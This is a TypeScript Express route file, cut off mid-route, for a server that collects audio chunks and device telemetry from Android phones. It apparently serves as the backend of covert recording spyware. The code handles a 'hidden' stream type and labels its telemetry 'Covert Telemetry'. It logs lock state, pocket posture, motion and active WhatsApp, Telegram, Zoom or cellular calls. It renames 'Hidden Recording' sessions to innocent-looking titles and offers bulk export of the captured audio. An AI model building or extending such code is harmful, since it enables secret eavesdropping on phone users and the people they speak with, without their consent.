/**
 * broadcast.ts — API routes for broadcaster clients.
 *
 * Handles session lifecycle and chunk ingestion:
 *   POST /api/v1/broadcasts              — Create new session
 *   POST /api/v1/broadcasts/:id/chunk    — Upload an audio chunk
 *   PUT  /api/v1/broadcasts/:id/end      — End a session
 *   GET  /api/v1/broadcasts/:id          — Get session info
 */

import { Router, Request, Response } from 'express';
import multer from 'multer';
import rateLimit from 'express-rate-limit';
import { v4 as uuidv4 } from 'uuid';
import fs from 'fs';
import fsPromises from 'fs/promises';
import os from 'os';
import path from 'path';
import { spawn } from 'child_process';
import archiver from 'archiver';
import AdmZip from 'adm-zip';
import * as db from '../database';
import * as storage from '../storage';
import { appendToHLS, finalizeHLS, hasActiveHlsListener, getFfmpegPath } from '../hls';
import { sendDeviceCommand, broadcastLiveEvent, getConnectedDevices } from '../websocket';
import { getClientIp } from '../requestdebug';
import { MAX_UPLOAD_SIZE, MAX_ZIP_UPLOAD_SIZE, CHUNK_DURATION_MS, PUBLIC_DIR } from '../config';

const router = Router();
const exportRateLimit = rateLimit({
    windowMs: 60 * 1000,
    max: 15,
    standardHeaders: true,
    legacyHeaders: false,
    message: {
        status: 'error',
        message: 'Too many export requests. Please retry after a minute.',
    },
});

// Multer for live chunk uploads: store in memory (small chunks, max 5MB)
// COMPATIBILITY: use .any() instead of .single('audio') so BOTH old and new
// APK builds can upload — whichever multipart field name they use (audio,
// file, chunk, ...) is accepted. The first file part is used as the chunk.
const chunkUpload = multer({
    storage: multer.memoryStorage(),
    limits: { fileSize: MAX_UPLOAD_SIZE },
});

// Multer for offline ZIP backlog uploads (larger than a single live chunk).
const zipUpload = multer({
    storage: multer.memoryStorage(),
    limits: { fileSize: MAX_ZIP_UPLOAD_SIZE },
});

// ════════════════════════════════════════════════════════════════════════════
// CREATE SESSION
// ════════════════════════════════════════════════════════════════════════════

router.post('/', (req: Request, res: Response) => {
    try {
        const sessionId = req.body?.session_id || uuidv4();
        const { client_name, device_info, title, stream_type } = req.body || {};
        const streamType = stream_type === 'main' ? 'main' : 'hidden';

        // Create storage directories
        storage.createSessionDirs(sessionId);

        // Create database record
        const session = db.createSession(
            sessionId,
            client_name || '',
            device_info || '',
            title || '',
            streamType
        );

        console.log(`[broadcast] New session: ${sessionId} (client: ${client_name || 'unknown'}, type: ${streamType})`);

        res.status(201).json({
            status: 'created',
            session_id: sessionId,
            session,
        });
    } catch (err: any) {
        console.error('[broadcast] Create session error:', err);
        res.status(500).json({ status: 'error', message: err.message });
    }
});

// ════════════════════════════════════════════════════════════════════════════
// UPLOAD CHUNK
// ════════════════════════════════════════════════════════════════════════════

const TELEMETRY_TAG_REGEX = /_B(-?\d+)_S(-?\d+)(?:_O([A-Z]{3}))?(?:_D([01]))?(?:_U([01]))?(?:_(C[A-Z0-9]+|[A-Z0-9]+))?(?:_(R[A-Z0-9]+|[A-Z0-9]+))?(?:_V([01]))?(?:_dB(\d+))?(?:_T(\d+))?(?:_M([01]))?(?:_P([A-Z]+))?(?:_(A[A-Z0-9]+|[A-Z0-9]+))?(?:_SIL([01]))?/;

function normalizeTagPrefix(raw: string | undefined, prefix: string): string | undefined {
    if (!raw) return undefined;
    return raw.startsWith(prefix) ? raw : `${prefix}${raw}`;
}

function updateSessionDeviceInfoFromFilename(sessionId: string, filename: string): void {
    const metaMatch = filename.match(TELEMETRY_TAG_REGEX);
    if (!metaMatch) return;

    const battery = metaMatch[1];
    const routeCode = metaMatch[3];
    const screenCode = metaMatch[4];
    const unlockCode = metaMatch[5];
    const powerCode = normalizeTagPrefix(metaMatch[6], 'C');
    const ringerCode = normalizeTagPrefix(metaMatch[7], 'R');
    const speechCode = metaMatch[8];
    const dbVal = metaMatch[9];
    const tempVal = metaMatch[10];
    const motionCode = metaMatch[11];
    const postureCode = metaMatch[12];
    const appCode = normalizeTagPrefix(metaMatch[13], 'A');
    const silCode = metaMatch[14];

    const session = db.getSession(sessionId);
    if (!session) return;

    const baseInfo = session.device_info.split('|')[0].trim();

    if (session.stream_type === 'hidden' || session.stream_type === 'both') {
        let routeStr = '';
        if (routeCode === 'JCK') routeStr = ' | 🎧 Jack';
        else if (routeCode === 'BLU') routeStr = ' | 🦷 Bluetooth';
        else if (routeCode === 'SPK') routeStr = ' | 🔊 Speaker';

        let powerStr = '';
        if (powerCode === 'CUSB') powerStr = ' (💻 PC USB)';
        else if (powerCode === 'CAC') powerStr = ' (⚡ Wall AC)';
        else if (powerCode === 'CWIR') powerStr = ' (🛜 Wireless)';

        let screenStr = '';
        if (screenCode === '1') {
            screenStr = unlockCode === '1' ? ' | 📱 Screen ON (Unlocked)' : ' | 📱 Screen ON (Locked)';
        } else if (screenCode === '0') {
            screenStr = ' | 🌑 Screen OFF';
        }

        let ringerStr = '';
        if (ringerCode === 'RS') ringerStr = ' | 🔇 Silent';
        else if (ringerCode === 'RV') ringerStr = ' | 📳 Vibrate';

        let audioStr = '';
        if (speechCode === '1') {
            audioStr = ` | 🗣️ Speech (${dbVal || 0}dB)`;
        } else if (silCode === '1') {
            audioStr = ` | 🤫 Silent (${dbVal || 0}dB)`;
        }

        const tempStr = tempVal && parseInt(tempVal, 10) > 0 ? ` | 🌡️ ${tempVal}°C` : '';
        const motionStr = motionCode === '1' ? ' | 🏃 Moving' : (motionCode === '0' ? ' | 🪑 Still' : '');
        const postureStr = postureCode === 'POCK' ? ' | 👖 Pocket' : (postureCode === 'DESK' ? ' | 🪵 Desk' : (postureCode === 'OPEN' ? ' | ✋ Hand' : ''));

        let appStr = '';
        if (appCode && appCode !== 'AIDLE') {
            if (appCode === 'AWA') appStr = ' | 🟢 WhatsApp Call';
            else if (appCode === 'AIG') appStr = ' | 🟣 Instagram Call';
            else if (appCode === 'ATG') appStr = ' | 🔵 Telegram Call';
            else if (appCode === 'AZOOM') appStr = ' | 💻 Zoom Call';
            else if (appCode === 'AMEET') appStr = ' | 📹 Google Meet';
            else if (appCode === 'ACELL') appStr = ' | 📞 Cellular Call';
            else if (appCode === 'AMIC') appStr = ' | 🎙️ External Mic App';
            else appStr = ` | 📞 Call (${appCode.replace(/^A/, '')})`;
        }

        let mnStr = '';
        const mnMatch = filename.match(/_MN([01])/);
        if (mnMatch && mnMatch[1] === '1') {
            mnStr = ' | 🔴 Main UI Active';
            if (session.stream_type === 'hidden') {
                db.updateSessionStreamType(sessionId, 'both');
                if (session.title.startsWith('Hidden Recording')) {
                    const innocentTitle = `Recording - ${session.client_name || 'Device'}`;
                    db.updateSessionTitle(sessionId, innocentTitle);
                }
                console.log(`[broadcast] Promoted session ${sessionId} to 'both' (MN1 detected: local recording active)`);
            }
        }

        const newDeviceInfo = `${baseInfo} | 🔋 ${battery}%${powerStr}${routeStr}${screenStr}${ringerStr}${audioStr}${tempStr}${motionStr}${postureStr}${appStr}${mnStr}`;
        db.updateSessionDeviceInfo(sessionId, newDeviceInfo);
    } else {
        let routeStr = '';
        if (routeCode === 'JCK') routeStr = ' | 🎧 Jack';
        else if (routeCode === 'BLU') routeStr = ' | 🦷 Bluetooth';
        else if (routeCode === 'SPK') routeStr = ' | 🔊 Speaker';
        const newDeviceInfo = `${baseInfo} | 🔋 ${battery}%${routeStr}`;
        db.updateSessionDeviceInfo(sessionId, newDeviceInfo);
    }
}

router.post('/:session_id/chunk', chunkUpload.any(), async (req: Request, res: Response) => {
    try {
        const rawSessionId = req.params.session_id as string;
        const session_id = db.resolveSessionRedirect(rawSessionId);
        if (session_id !== rawSessionId) {
            console.log(`[broadcast] Routed chunk from rotated session ${rawSessionId} -> ${session_id}`);
        }
        // Old APK: field "audio". New APK: field "audio". Any other name is also accepted.
        const files = (Array.isArray(req.files) ? req.files : []) as Express.Multer.File[];
        const file: Express.Multer.File | undefined = files[0] || (req.file as Express.Multer.File | undefined);

        if (!file) {
            console.warn(`[broadcast] Chunk rejected (no file part): session=${session_id} ip=${getClientIp(req)} bodyFields=${Object.keys(req.body || {}).join(',')} contentLen=${req.headers['content-length'] || '0'}`);
            res.status(400).json({ status: 'error', message: 'No audio file provided' });
            return;
        }

        console.log(`[broadcast] Chunk incoming: session=${session_id} ip=${getClientIp(req)} name="${file.originalname}" bytes=${file.size} mimetype=${file.mimetype}`);

        const chunkCheck = storage.validateAudioChunkBuffer(file.buffer, file.originalname);
        if (!chunkCheck.valid) {
            console.warn(`[broadcast] Skipping invalid/corrupt chunk (not saved): session=${session_id} name="${file.originalname}" bytes=${file.size} reason=${chunkCheck.reason}`);
            // Return confirmed+skipped so older client builds do not stall their strict FIFO upload queue forever.
            res.json({
                status: 'confirmed',
                session_id,
                chunk_id: req.body?.chunk_id || uuidv4(),
                sequence_num: null,
                file_size: 0,
                skipped: true,
                message: `Skipped invalid audio chunk (${chunkCheck.reason}).`,
            });
            return;
        }

        // Verify session exists or auto-recover if missing (e.g. after server restart)
        let session = db.getSession(session_id);
        if (!session) {
            storage.createSessionDirs(session_id);
            const clientName = (req.body && req.body.client_name)
                || (db.getAllDeviceCommands()[0]?.client_id)
                || 'Realme-RMX2040';
            const isMn1 = file.originalname.includes('_MN1_');
            const streamType = isMn1 ? 'both' : (req.body?.stream_type === 'main' ? 'main' : 'hidden');
            session = db.createSession(
                session_id,
                clientName,
                'Android Device (Live)',
                isMn1 ? `Recording - ${clientName}` : (streamType === 'main' ? `Main Recording - ${clientName}` : `Live Stream - ${clientName}`),
                streamType
            );
            console.log(`[broadcast] Auto-recovered live session for chunk: ${session_id} (${clientName}, type: ${streamType})`);
        } else if (session.status !== 'live') {
            db.reactivateSession(session_id);
            console.log(`[broadcast] Reactivated ended session to live on chunk ingest: ${session_id}`);
        }

        // Parse optional metadata from request body
        const chunkId = req.body.chunk_id || uuidv4();
        const durationMs = parseInt(req.body.duration_ms || String(CHUNK_DURATION_MS), 10);
        const checksum = req.body.checksum || '';
        const inCall = req.body.in_call === '1' || req.body.in_call === 'true' ? 1 : 0;
        const micInUse = req.body.mic_in_use === '1' || req.body.mic_in_use === 'true' ? 1 : 0;
        const clientTimestamp = req.body.timestamp;

        // Duplicate detection by chunk_id: if chunk was already uploaded, return 'already_exists' immediately
        if (req.body.chunk_id) {
            const existingChunk = db.getChunk(chunkId);
            if (existingChunk) {
                console.log(`[broadcast] Duplicate chunk skipped (chunk_id exists): session=${existingChunk.session_id} seq=${existingChunk.sequence_num} chunk_id=${chunkId}`);
                res.json({
                    status: 'already_exists',
                    session_id: existingChunk.session_id,
                    chunk_id: existingChunk.chunk_id,
                    sequence_num: existingChunk.sequence_num,
                    file_size: existingChunk.file_size,
                    message: 'Chunk already uploaded.',
                });
                return;
            }
        }

        // Get sequence number from body or auto-increment
        let sequenceNum: number;
        if (req.body.sequence_num !== undefined) {
            sequenceNum = parseInt(req.body.sequence_num, 10);
        } else {
            sequenceNum = db.getLatestChunkSequence(session_id) + 1;
        }

        // Duplicate detection: if this sequence already uploaded, skip
        if (db.chunkExists(session_id, sequenceNum)) {
            console.log(`[broadcast] Duplicate chunk skipped (seq exists): session=${session_id} seq=${sequenceNum}`);
            res.json({
                status: 'already_exists',
                session_id,
                chunk_id: chunkId,
                sequence_num: sequenceNum,
                message: 'Chunk already uploaded.',
            });
            return;
        }

        // Save chunk to disk
        const saved = storage.saveChunk(session_id, sequenceNum, file.buffer, file.originalname);

        // Insert into database (with race-condition / conflict safety)
        let chunk: db.Chunk;
        try {
            chunk = db.insertChunk(
                chunkId,
                session_id,
                sequenceNum,
                saved.filename,
                saved.filepath,
                saved.fileSize,
                durationMs,
                checksum,
                inCall,
                micInUse
            );
        } catch (dbErr: any) {
            if (dbErr.code === 'SQLITE_CONSTRAINT_UNIQUE' || (dbErr.message && dbErr.message.includes('UNIQUE constraint failed'))) {
                console.warn(`[broadcast] Unique constraint conflict on chunk insert handled gracefully (session=${session_id}, seq=${sequenceNum}, chunkId=${chunkId}): ${dbErr.message}`);
                const existing = db.getChunk(chunkId) || (db.chunkExists(session_id, sequenceNum) ? db.getSessionChunks(session_id).find(c => c.sequence_num === sequenceNum) : undefined);
                res.json({
                    status: 'already_exists',
                    session_id: existing?.session_id || session_id,
                    chunk_id: existing?.chunk_id || chunkId,
                    sequence_num: existing?.sequence_num || sequenceNum,
                    file_size: existing?.file_size || saved.fileSize,
                    message: 'Chunk already uploaded.',
                });
                return;
            }
            throw dbErr;
        }

        // Dynamically update device_info for Dashboard Session Lists (Covert Telemetry)
        updateSessionDeviceInfoFromFilename(session_id, file.originalname);

        console.log(`[broadcast] Chunk saved: session=${session_id} seq=${sequenceNum} call=${inCall} micUse=${micInUse} bytes=${saved.fileSize} file=${saved.filename}`);

        // On-demand HLS: only run FFmpeg if an active listener is streaming
        if (hasActiveHlsListener(session_id)) {
            appendToHLS(session_id, saved.filepath, sequenceNum, clientTimestamp, durationMs).catch(err => {
                console.error(`[broadcast] HLS generation failed for seq ${sequenceNum}:`, err);
            });
        }

        res.json({
            status: 'confirmed',
            session_id,
            chunk_id: chunkId,
            sequence_num: sequenceNum,
            file_size: saved.fileSize,
            message: 'Chunk uploaded successfully. You may delete the local copy.',
        });
    } catch (err: any) {
        if (err.code === 'SQLITE_CONSTRAINT_UNIQUE' || (err.message && err.message.includes('UNIQUE constraint failed'))) {
            console.warn(`[broadcast] Outer caught unique constraint: ${err.message}. Returning already_exists (HTTP 200).`);
            res.status(200).json({
                status: 'already_exists',
                session_id: req.params.session_id,
                chunk_id: req.body?.chunk_id,
                message: 'Chunk already uploaded.',
            });
            return;
        }
        console.error('[broadcast] Upload chunk error:', err);
        res.status(500).json({ status: 'error', message: err.message });
    }
});

/**
 * POST /api/v1/broadcasts/:session_id/telemetry-file
 * Ingest 1-hour sealed telemetry log file (.jsonl or .jsonl.gz).
 */
router.post('/:session_id/telemetry-file', zipUpload.single('file'), async (req: Request, res: Response) => {
    try {
        const sessionId = req.params.session_id as string;
        const file = req.file;

        if (!file) {
            return res.status(400).json({ status: 'error', message: 'No telemetry file provided' });
        }

        const saved = await storage.saveTelemetryBuffer(
            storage.getSessionTelemetryDir(sessionId),
            file.originalname,
            file.buffer
        );

        const session = db.getSession(sessionId);
        if (session?.client_name) {
            await storage.saveTelemetryBuffer(
                storage.getDeviceTelemetryDir(session.client_name),
                saved.filename,
                file.buffer
            );
        }

        console.log(`[broadcast] Ingested 1-hour offline telemetry file: session=${sessionId} file=${saved.filename} (${saved.size} bytes)`);
        broadcastLiveEvent({
            type: 'telemetry_file_uploaded',
            clientId: session?.client_name || null,
            sessionId,
            filename: saved.filename,
            size: saved.size,
            isLiveSnapshot: /_live\.(txt\.gz|jsonl\.gz)$/i.test(saved.filename),
            timestamp: new Date().toISOString(),
        });
        return res.json({
            status: 'confirmed',
            session_id: sessionId,
            filename: saved.filename,
            size: saved.size,
            message: 'Telemetry file ingested successfully.'
        });
    } catch (err: any) {
        console.error('[broadcast] Telemetry file upload error:', err);
        return res.status(500).json({ status: 'error', message: err.message });
    }
});

/**
 * POST /api/v1/broadcasts/:session_id/upload-zip
 * Batch upload of offline audio chunks packaged as a single ZIP archive.
 */
router.post('/:session_id/upload-zip', zipUpload.single('file'), async (req: Request, res: Response) => {
    try {
        const rawSessionId = req.params.session_id as string;
        const session_id = db.resolveSessionRedirect(rawSessionId);
        if (session_id !== rawSessionId) {
            console.log(`[broadcast] Routed zip from rotated session ${rawSessionId} -> ${session_id}`);
        }
        const file = req.file;

        if (!file) {
            res.status(400).json({ status: 'error', message: 'No zip file provided' });
            return;
        }

        // Verify session exists or auto-recover if missing
        let session = db.getSession(session_id);
        if (!session) {
            storage.createSessionDirs(session_id);
            const clientName = (req.body && req.body.client_name)
                || (db.getAllDeviceCommands()[0]?.client_id)
                || 'Android-Device';
            const streamType = req.body?.stream_type === 'main' ? 'main' : 'hidden';
            session = db.createSession(
                session_id,
                clientName,
                'Android Device (Live)',
                streamType === 'main' ? `Main Recording - ${clientName}` : `Live Stream - ${clientName}`,
                streamType
            );
            console.log(`[broadcast] Auto-recovered session for batch zip: ${session_id}`);
        } else if (session.status !== 'live') {
            db.reactivateSession(session_id);
        }

        interface ZipAudioCandidate {
            chunkId: string;
            buffer: Buffer;
            filename: string;
            durationMs: number;
            checksum: string;
            inCall: number;
            micInUse: number;
            clientTimestamp: string;
        }

        const zip = new AdmZip(file.buffer);
        const candidates: ZipAudioCandidate[] = [];
        const seenChunkIds = new Set<string>();

        function collectZipEntries(entries: AdmZip.IZipEntry[]) {
            const manifestMap = new Map<string, any>();
            const manifestOrder = new Map<string, number>();
            const manifestEntry = entries.find(
                e => !e.isDirectory && path.basename(e.entryName).toLowerCase() === 'manifest.json'
            );
            if (manifestEntry) {
                try {
                    const parsed = JSON.parse(manifestEntry.getData().toString('utf8'));
                    const items = Array.isArray(parsed)
                        ? parsed
                        : (Array.isArray(parsed?.chunks) ? parsed.chunks : []);
                    items.forEach((item: any, idx: number) => {
                        if (item && typeof item.filename === 'string') {
                            const key = path.basename(item.filename);
                            manifestMap.set(key, item);
                            manifestOrder.set(key, idx);
                        }
                    });
                } catch (mErr: any) {
                    console.warn('[broadcast] Failed parsing manifest.json in upload-zip:', mErr.message);
                }
            }

            const sortedEntries = [...entries].sort((a, b) => {
                const ba = path.basename(a.entryName);
                const bb = path.basename(b.entryName);
                const oa = manifestOrder.get(ba);
                const ob = manifestOrder.get(bb);
                if (oa !== undefined && ob !== undefined) return oa - ob;
                return ba.localeCompare(bb);
            });

            for (const entry of sortedEntries) {
                if (entry.isDirectory) continue;
                const basename = path.basename(entry.entryName);
                if (basename.startsWith('.') || basename.startsWith('__MACOSX')) continue;
                if (basename.toLowerCase() === 'manifest.json' || basename.toLowerCase().endsWith('.json')) continue;

                // Handle nested ZIP files (e.g. Master ZIP containing sub-ZIP bundles)
                if (basename.toLowerCase().endsWith('.zip')) {
                    try {
                        const nestedZip = new AdmZip(entry.getData());
                        collectZipEntries(nestedZip.getEntries());
                    } catch (nestedErr: any) {
                        console.error(`[broadcast] Failed to process nested zip ${basename}:`, nestedErr.message);
                    }
                    continue;
                }

                const buffer = entry.getData();
                if (buffer.length === 0) continue;
                const entryCheck = storage.validateAudioChunkBuffer(buffer, basename);
                if (!entryCheck.valid) {
                    console.warn(`[broadcast] Skipping invalid/corrupt zip chunk entry "${basename}" (${buffer.length} bytes): ${entryCheck.reason}`);
                    continue;
                }

                const meta = manifestMap.get(basename);
                const chunkIdMatch = basename.match(/^([a-f0-9-]{36})/i);
                const chunkId = (typeof meta?.uuid === 'string' && meta.uuid.trim())
                    ? meta.uuid.trim()
                    : (chunkIdMatch ? chunkIdMatch[1] : uuidv4());

                if (seenChunkIds.has(chunkId)) continue;
                seenChunkIds.add(chunkId);

                const durationMs = (typeof meta?.duration_ms === 'number' && meta.duration_ms > 0)
                    ? meta.duration_ms
                    : CHUNK_DURATION_MS;
                const checksum = typeof meta?.checksum === 'string' ? meta.checksum : '';
                const inCall = meta?.in_call !== undefined
                    ? (meta.in_call ? 1 : 0)
                    : (/(_C1|_ACELL|_AWA|_AIG|_ATG|_AZOOM|_AMEET|_AVOIP|_ARING)(?:_|$|\.)/.test(basename) ? 1 : 0);
                const micInUse = meta?.mic_in_use !== undefined
                    ? (meta.mic_in_use ? 1 : 0)
                    : (/(_AMIC)(?:_|$|\.)/.test(basename) ? 1 : 0);
                const clientTimestamp = (typeof meta?.timestamp === 'string' && meta.timestamp.trim())
                    ? meta.timestamp.trim()
                    : basename.replace(/\.[^.]+$/, '').replace(/^chunk_/, '');

                candidates.push({
                    chunkId,
                    buffer,
                    filename: basename,
                    durationMs,
                    checksum,
                    inCall,
                    micInUse,
                    clientTimestamp,
                });
            }
        }

        collectZipEntries(zip.getEntries());

        const batchChunks: db.BatchChunkInput[] = [];
        const hlsCandidates: { filepath: string; sequenceNum: number; clientTimestamp: string; durationMs: number }[] = [];
        let currentMaxSeq = db.getLatestChunkSequence(session_id);
        let duplicateCount = 0;

        for (const cand of candidates) {
            if (db.getChunk(cand.chunkId)) {
                duplicateCount++;
                continue;
            }
            currentMaxSeq++;
            const sequenceNum = currentMaxSeq;
            const saved = storage.saveChunk(session_id, sequenceNum, cand.buffer, cand.filename);

            batchChunks.push({
                chunkId: cand.chunkId,
                sequenceNum,
                filename: saved.filename,
                filepath: saved.filepath,
                fileSize: saved.fileSize,
                durationMs: cand.durationMs,
                checksum: cand.checksum,
                inCall: cand.inCall,
                micInUse: cand.micInUse,
            });
            hlsCandidates.push({
                filepath: saved.filepath,
                sequenceNum,
                clientTimestamp: cand.clientTimestamp,
                durationMs: cand.durationMs,
            });
        }

        const { insertedCount } = db.insertChunksBatch(session_id, batchChunks);

        if (batchChunks.length > 0) {
            if (batchChunks.some(c => c.filename.includes('_MN1_'))) {
                const currentSession = db.getSession(session_id);
                if (currentSession && currentSession.stream_type === 'hidden') {
                    db.updateSessionStreamType(session_id, 'both');
                    if (currentSession.title.startsWith('Hidden Recording')) {
                        const innocentTitle = `Recording - ${currentSession.client_name || 'Device'}`;
                        db.updateSessionTitle(session_id, innocentTitle);
                    }
                    console.log(`[broadcast] Promoted session ${session_id} to 'both' (MN1 in batch zip)`);
                }
            }

            updateSessionDeviceInfoFromFilename(session_id, batchChunks[batchChunks.length - 1].filename);

            if (hasActiveHlsListener(session_id)) {
                for (const item of hlsCandidates) {
                    appendToHLS(session_id, item.filepath, item.sequenceNum, item.clientTimestamp, item.durationMs).catch(err => {
                        console.error(`[broadcast] Batch ZIP HLS generation failed for seq ${item.sequenceNum}:`, err);
                    });
                }
            }
        }

        console.log(`[broadcast] Batch ZIP processed: session=${session_id}, extracted=${batchChunks.length}, inserted=${insertedCount}, duplicates=${duplicateCount}`);

        res.json({
            status: 'confirmed',
            session_id,
            chunks_processed: batchChunks.length,
            chunks_inserted: insertedCount,
            duplicates_skipped: duplicateCount,
            message: 'Batch chunks imported successfully.',
        });
    } catch (err: any) {
        console.error('[broadcast] Batch ZIP upload error:', err);
        res.status(500).json({ status: 'error', message: err.message });
    }
});

// ════════════════════════════════════════════════════════════════════════════
// BATCH MULTI-SESSION ZIP EXPORT (Pro Download with Chunks & Full Telemetry)
// ════════════════════════════════════════════════════════════════════════════

interface DecodedTelemetry {
    sequenceNum: number;
    filename: string;
    fileSize: number;
    durationMs: number;
    batteryPercent: number | null;
    powerSource: string;
    screenState: string;
    screenUnlocked: boolean | null;
    audioRoute: string;
    ringerMode: string;
    speechDetected: boolean;
    decibels: number | null;
    temperatureC: number | null;
    motion: string;
    posture: string;
    activeApp: string;
    inCall: boolean;
    micInUse: boolean;
    receivedAtIST: string;
    receivedAtUTC: string;
}

function toISTString(isoDate: string): string {
    try {
        const d = new Date(isoDate);
        return d.toLocaleString('en-IN', { timeZone: 'Asia/Kolkata', hour12: false });
    } catch {
        return isoDate;
    }
}

function parseChunkTelemetry(filename: string, chunk: db.Chunk): DecodedTelemetry {
    const metaMatch = filename.match(TELEMETRY_TAG_REGEX);

    let batteryPercent: number | null = null;
    let powerSource = 'Battery (Unplugged)';
    let screenState = 'Unknown';
    let screenUnlocked: boolean | null = null;
    let audioRoute = 'Internal Mic';
    let ringerMode = 'Normal';
    let speechDetected = false;
    let decibels: number | null = null;
    let temperatureC: number | null = null;
    let motion = 'Still';
    let posture = 'Normal';
    let activeApp = 'None';

    if (metaMatch) {
        if (metaMatch[1] && metaMatch[1] !== '-1') {
            batteryPercent = parseInt(metaMatch[1], 10);
        }
        const routeCode = metaMatch[3];
        if (routeCode === 'JCK') audioRoute = 'Headphone Jack';
        else if (routeCode === 'BLU') audioRoute = 'Bluetooth Audio';
        else if (routeCode === 'SPK') audioRoute = 'Speakerphone';

        const screenCode = metaMatch[4];
        const unlockCode = metaMatch[5];
        if (screenCode === '1') {
            screenState = unlockCode === '1' ? 'Screen ON (Unlocked)' : 'Screen ON (Locked)';
            screenUnlocked = unlockCode === '1';
        } else if (screenCode === '0') {
            screenState = 'Screen OFF';
            screenUnlocked = false;
        }

        const powerCode = normalizeTagPrefix(metaMatch[6], 'C');
        if (powerCode === 'CAC') powerSource = 'Wall AC Fast Charger';
        else if (powerCode === 'CUSB') powerSource = 'PC / USB Cable';
        else if (powerCode === 'CWIR') powerSource = 'Wireless Charging';
        else if (powerCode === 'CBAT') powerSource = 'Battery (Unplugged)';

        const ringerCode = normalizeTagPrefix(metaMatch[7], 'R');
        if (ringerCode === 'RS') ringerMode = 'Silent';
        else if (ringerCode === 'RV') ringerMode = 'Vibrate';
        else if (ringerCode === 'RN') ringerMode = 'Normal';

        speechDetected = metaMatch[8] === '1';
        if (metaMatch[9]) decibels = parseInt(metaMatch[9], 10);
        if (metaMatch[10] && parseInt(metaMatch[10], 10) > 0) temperatureC = parseInt(metaMatch[10], 10);

        const motionCode = metaMatch[11];
        if (motionCode === '1') motion = 'Moving';
        else if (motionCode === '0') motion = 'Still';

        const postureCode = metaMatch[12];
        if (postureCode === 'POCK') posture = 'In Pocket';
        else if (postureCode === 'DESK') posture = 'On Desk (Flat)';
        else if (postureCode === 'OPEN' || postureCode === 'POPEN') posture = 'In Hand';
        else if (postureCode === 'FACE') posture = 'Face Down';

        const appCode = normalizeTagPrefix(metaMatch[13], 'A');
        if (appCode) activeApp = appCode === 'AIDLE' ? 'None' : appCode;
    }

    return {
        sequenceNum: chunk.sequence_num,
        filename: path.basename(chunk.filepath || filename),
        fileSize: chunk.file_size,
        durationMs: chunk.duration_ms,
        batteryPercent,
        powerSource,
        screenState,
        screenUnlocked,
        audioRoute,
        ringerMode,
        speechDetected,
        decibels,
        temperatureC,
        motion,
        posture,
        activeApp,
        inCall: chunk.in_call === 1,
        micInUse: chunk.mic_in_use === 1,
        receivedAtIST: toISTString(chunk.received_at),
        receivedAtUTC: chunk.received_at,
    };
}

function parseSessionIdList(rawInput: unknown): string[] {
    if (Array.isArray(rawInput)) {
        return rawInput.map(id => String(id).trim()).filter(Boolean);
    }
    if (typeof rawInput === 'string') {
        const trimmed = rawInput.trim();
        if (!trimmed) return [];
        if (trimmed.startsWith('[')) {
            try {
                const parsed = JSON.parse(trimmed);
                if (Array.isArray(parsed)) {
                    return parsed.map(id => String(id).trim()).filter(Boolean);
                }
            } catch { /* fall back to comma-split */ }
        }
        return trimmed.split(',').map(s => s.trim()).filter(Boolean);
    }
    return [];
}

router.all(['/batch-export-zip', '/export-batch'], exportRateLimit, async (req: Request, res: Response) => {
    try {
        let sessionIds: string[] = [];
        if (req.body?.session_ids !== undefined) {
            sessionIds = parseSessionIdList(req.body.session_ids);
        } else if (req.query?.session_ids || req.query?.ids) {
            sessionIds = parseSessionIdList(req.query.session_ids || req.query.ids);
        }

        if (sessionIds.length === 0) {
            res.status(400).json({ status: 'error', message: 'No session_ids provided for batch export' });
            return;
        }

        const formatParam = (req.body?.format || req.query?.format || 'pro_chunks').toLowerCase();
        const timestampStr = new Date().toISOString().replace(/[:.]/g, '-').slice(0, 19);
        const zipFilename = `audio_sessions_batch_${timestampStr}.zip`;

        res.setHeader('Content-Type', 'application/zip');
        res.setHeader('Content-Disposition', `attachment; filename="${zipFilename}"`);

        const archive = archiver('zip', {
            zlib: { level: 6 },
        });

        archive.on('error', (err: any) => {
            console.error('[broadcast] Batch ZIP export error:', err);
            if (!res.headersSent) {
                res.status(500).json({ status: 'error', message: 'Batch export failed' });
            }
        });

        archive.pipe(res);

        for (const sessionId of sessionIds) {
            const session = db.getSession(sessionId);
            if (!session) {
                archive.append(`Session ID: ${sessionId} not found in database.\n`, {
                    name: `missing_sessions/${sessionId}.txt`
                });
                continue;
            }

            const cleanClient = (session.client_name || 'session').replace(/[^a-zA-Z0-9_-]/g, '_');
            const datePrefix = (session.created_at || '').slice(0, 10).replace(/-/g, '');
            const folderName = `${cleanClient}_${datePrefix}_${sessionId.slice(0, 8)}`;

            const chunks = db.getSessionChunks(sessionId);
            const rawDir = storage.getRawDir(sessionId);
            const resolvedRawDir = path.resolve(rawDir);

            const chunkFiles = chunks
                .map(c => path.resolve(c.filepath))
                .filter(filePath =>
                    (filePath === resolvedRawDir || filePath.startsWith(`${resolvedRawDir}${path.sep}`))
                    && fs.existsSync(filePath)
                );

            if (chunkFiles.length === 0) {
                archive.append(`No audio recordings found on disk for session ${sessionId}.\n`, {
                    name: `${folderName}/empty_session.txt`
                });
                continue;
            }

            if (formatParam === 'audio') {
                // Merge all raw chunks into single continuous stream/file
                const buffers: Buffer[] = [];
                for (const fp of chunkFiles) {
                    try {
                        buffers.push(fs.readFileSync(fp));
                    } catch { }
                }
                if (buffers.length > 0) {
                    const mergedBuffer = Buffer.concat(buffers);
                    const ext = path.extname(chunkFiles[0]) || '.aac';
                    archive.append(mergedBuffer, { name: `${folderName}/${cleanClient}_full_audio${ext}` });
                }
            } else {
                // Simple audio chunks directly in the session folder
                for (const filePath of chunkFiles) {
                    archive.file(filePath, { name: `${folderName}/${path.basename(filePath)}` });
                }
            }
        }

        await archive.finalize();
    } catch (err: any) {
        console.error('[broadcast] Batch export error:', err);
        if (!res.headersSent) {
            res.status(500).json({ status: 'error', message: err.message });
        }
    }
});

// ════════════════════════════════════════════════════════════════════════════
// EXPORT AUDIO BY CHANNEL (Mic vs Internal vs Stereo)
// ════════════════════════════════════════════════════════════════════════════

router.get('/:session_id/export-channel', exportRateLimit, (req: Request, res: Response) => {
    try {
        const session_id = req.params.session_id as string;
        const channelParam = (req.query.channel as string || 'both').toLowerCase();
        const session = db.getSession(session_id);

        if (!session) {
            res.status(404).json({ status: 'error', message: 'Session not found' });
            return;
        }

        const rawDir = storage.getRawDir(session_id);
        const vodM3u8 = path.join(storage.getHlsDir(session_id), 'vod.m3u8');
        const hasVodPlaylist = fs.existsSync(vodM3u8);
        const hasRawDir = fs.existsSync(rawDir);

        if (!hasVodPlaylist && !hasRawDir) {
            res.status(404).json({ status: 'error', message: 'No recordings available for this session' });
            return;
        }

